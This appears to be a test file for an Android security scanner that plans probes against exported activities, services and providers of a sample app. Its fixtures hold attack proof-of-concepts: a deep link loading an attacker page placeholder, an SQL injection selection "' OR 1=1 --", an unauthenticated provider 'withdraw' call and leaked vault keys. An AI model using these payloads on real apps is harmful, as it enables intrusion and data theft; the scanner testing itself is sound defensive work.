import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";

process.env.DATA_DIR = fs.mkdtempSync(path.join(os.tmpdir(), "helioscan-component-helper-"));
process.env.WORKSPACES_DIR = fs.mkdtempSync(path.join(os.tmpdir(), "helioscan-component-helper-ws-"));

const { planComponentHelperProbes, helperObservationProof } = await import("../src/dynamic/component-helper-probes.js");

const context = {
  apk: {
    package: "com.example.app",
    target_sdk: 34,
    components: {
      activities: [{
        name: "com.example.app.ExportedActivity",
        exported: true,
        intent_filters: [{
          actions: ["android.intent.action.VIEW"],
          categories: ["android.intent.category.DEFAULT", "android.intent.category.BROWSABLE"],
          data: [{ scheme: "demo", host: "open" }],
        }],
      }],
      services: [{ name: "com.example.app.SecretService", exported: true }],
      providers: [{ name: "com.example.app.SecretProvider", exported: true, authorities: ["com.example.app.provider"] }],
      receivers: [],
    },
  },
};

function document() {
  return {
    findings: [
      {
        id: "FN-1",
        severity: "critical",
        status: "confirmed",
        title: "Exported deep link loads attacker pages into a WebView",
        impact: "Any app can launch ExportedActivity with a hosted URL and execute page JavaScript.",
        proof_of_concept: {
          type: "adb",
          code: "adb shell am start -a android.intent.action.VIEW -n com.example.app/.ExportedActivity -d 'demo://open?url=<ATTACKER_PAGE_URL>'",
          steps: [],
        },
      },
      {
        id: "FN-2",
        severity: "medium",
        status: "confirmed",
        title: "Exported SecretService lets any app read device keys",
        impact: "Any installed app can bind to SecretService and call getDeviceKey(\"vault\").",
        proof_of_concept: {
          type: "manual",
          code: "SecretService api = SecretService.Stub.asInterface(binder); api.getDeviceKey(\"vault\");",
          steps: ["Bind to the service and call getDeviceKey(\"vault\")."],
        },
      },
      {
        id: "FN-3",
        severity: "medium",
        status: "confirmed",
        title: "Exported SecretProvider concatenates caller selection into raw SQL",
        impact: "Any app can query content://com.example.app.provider/accounts with a crafted selection.",
        evidence: [{
          excerpt: "<provider android:name=\".SecretProvider\" android:authorities=\"com.example.app.provider\" android:exported=\"true\" />",
          claim: "The provider is exported.",
        }],
        proof_of_concept: {
          type: "adb",
          code: "adb shell content query --uri content://com.example.app.provider/accounts --where \"' OR 1=1 --\"",
          steps: [],
          request: {
            commands: [{
              argv: ["shell", "content", "query", "--uri", "content://com.example.app.provider/accounts", "--where", "' OR 1=1 --"],
            }],
          },
        },
      },
      {
        id: "FN-4",
        severity: "medium",
        status: "confirmed",
        title: "Exported SecretProvider withdrawal call lacks caller authentication",
        impact: "Any app can invoke call(\"withdraw\") with arbitrary extras on SecretProvider.",
        proof_of_concept: {
          type: "manual",
          code: "Bundle extras = new Bundle();\nextras.putLong(\"accountId\", 1L);\nextras.putInt(\"amount\", 1);\nBundle result = getContentResolver().call(Uri.parse(\"content://com.example.app.provider\"), \"withdraw\", null, extras);",
          steps: [],
        },
      },
    ],
  };
}

test("plans high-impact helper probes for exported service, provider and activity findings", () => {
  const plans = planComponentHelperProbes({ context, document: document(), moduleResult: { commands: [] } });
  const operations = plans.map((item) => `${item.component.kind}|${item.spec.operation}|${item.component.name}`);

  assert.ok(plans.length <= 6);
  assert.ok(plans.some((item) => item.spec.operation === "probe_service" && item.spec.extras?.probe_key === "vault"));
  assert.ok(plans.some((item) => item.spec.operation === "query_provider" && item.spec.data === "content://com.example.app.provider/accounts"));
  assert.ok(plans.some((item) => item.spec.operation === "call_provider" && item.spec.action === "withdraw"));
  const activityPlans = plans.filter((item) => item.component.kind === "activity");
  assert.equal(activityPlans.length, 1, `one deduplicated activity probe expected, got ${operations.join(", ")}`);
  assert.equal(activityPlans[0].needsAttackerPage, true);
  assert.match(activityPlans[0].spec.data, /<ATTACKER_PAGE_URL>/);
});

test("does not use a finding probe when its component is not exported", () => {
  const hidden = JSON.parse(JSON.stringify(context));
  hidden.apk.components.services[0].exported = false;
  const doc = document();
  doc.findings = doc.findings.filter((finding) => finding.id === "FN-2");
  const plans = planComponentHelperProbes({ context: hidden, document: doc, moduleResult: { commands: [] } });
  assert.equal(plans.some((item) => item.component.name === "com.example.app.SecretService"), false);
});

test("plans helper probes for bundled unprotected exported components from findings", () => {
  const libraryContext = {
    apk: {
      package: "com.example.app",
      target_sdk: 34,
      components: {
        activities: [{ name: "androidx.compose.ui.tooling.PreviewActivity", exported: true }],
        services: [{
          name: "com.google.android.gms.auth.api.signin.RevocationBoundService",
          exported: true,
          permission: "com.google.android.gms.auth.api.signin.permission.REVOCATION_NOTIFICATION",
        }],
        providers: [{
          name: "expo.modules.clipboard.ClipboardFileProvider",
          exported: true,
          authorities: ["com.example.app.clipboard"],
        }],
        receivers: [],
      },
    },
  };
  const doc = {
    findings: [
      {
        id: "FN-6",
        severity: "medium",
        title: "Compose tooling PreviewActivity is exported without permission",
        proof_of_concept: {
          type: "adb",
          code: "adb shell am start -n com.example.app/androidx.compose.ui.tooling.PreviewActivity",
        },
      },
      {
        id: "FN-9",
        severity: "low",
        title: "Exported content provider ClipboardFileProvider is accessible without permission",
        proof_of_concept: {
          type: "adb",
          code: "adb shell content query --uri content://com.example.app.clipboard/",
        },
      },
    ],
  };
  const plans = planComponentHelperProbes({ context: libraryContext, document: doc, moduleResult: { commands: [] } });
  const operations = plans.map((item) => `${item.component.kind}|${item.spec.operation}|${item.component.name}`);
  assert.ok(plans.some((item) => item.component.name === "androidx.compose.ui.tooling.PreviewActivity" && item.spec.operation === "start_activity"));
  assert.ok(plans.some((item) => item.component.name === "expo.modules.clipboard.ClipboardFileProvider" && ["query_provider", "open_provider_file"].includes(item.spec.operation)));
  assert.equal(plans.some((item) => item.component.name.includes("RevocationBoundService")), false, operations.join(", "));
});

test("helper proof output exposes returned service data, provider rows and attacker-page files", () => {
  const proof = helperObservationProof({
    status: "confirmed",
    operation: "probe_service",
    component: { kind: "service", name: "com.example.app.SecretService" },
    helper: { package_name: "com.helioscan.probe.p123" },
    probe: {
      bound: true,
      transactions: [{ code: 1, reply_size: 20, data_returned: true, reply_excerpt: "....v.a.u.l.t.-.k.e.y.-.9.1.3.7....." }],
    },
  });
  assert.match(proof.command, /helper app com\.helioscan\.probe\.p123 \(separate UID\)/);
  assert.match(proof.command, /probe_service/);
  assert.match(proof.command, /com\.example\.app\.SecretService/);
  assert.doesNotMatch(proof.command, /ProbeActivity/);
  assert.match(proof.output, /Binder transaction code=1/);
  assert.match(proof.output, /vault-key-9137/);

  const provider = helperObservationProof({
    status: "confirmed",
    operation: "call_provider",
    component: { kind: "provider", name: "com.example.app.SecretProvider" },
    probe: { called: true, ok: true, method: "withdraw", result: { owner: "alice", balance: 4999, flag: "FLAG{x}" } },
  });
  assert.match(provider.output, /call\(withdraw\)/);
  assert.match(provider.output, /owner.*alice/);

  const webview = helperObservationProof({
    status: "confirmed",
    operation: "start_activity",
    component: { kind: "activity", name: "com.example.app.DeepLinkActivity" },
    attacker_page: {
      result: {
        methods: ["getToken", "readFile"],
        files: [{ path: "/data/data/com.example.app/shared_prefs/lab_prefs.xml", content: "<map><string name=\"device_key_vault\">vault-key-9137</string></map>" }],
      },
    },
  });
  assert.match(webview.output, /DocumentBridge methods: getToken, readFile/);
  assert.match(webview.output, /lab_prefs\.xml/);
  assert.match(webview.output, /vault-key-9137/);
});
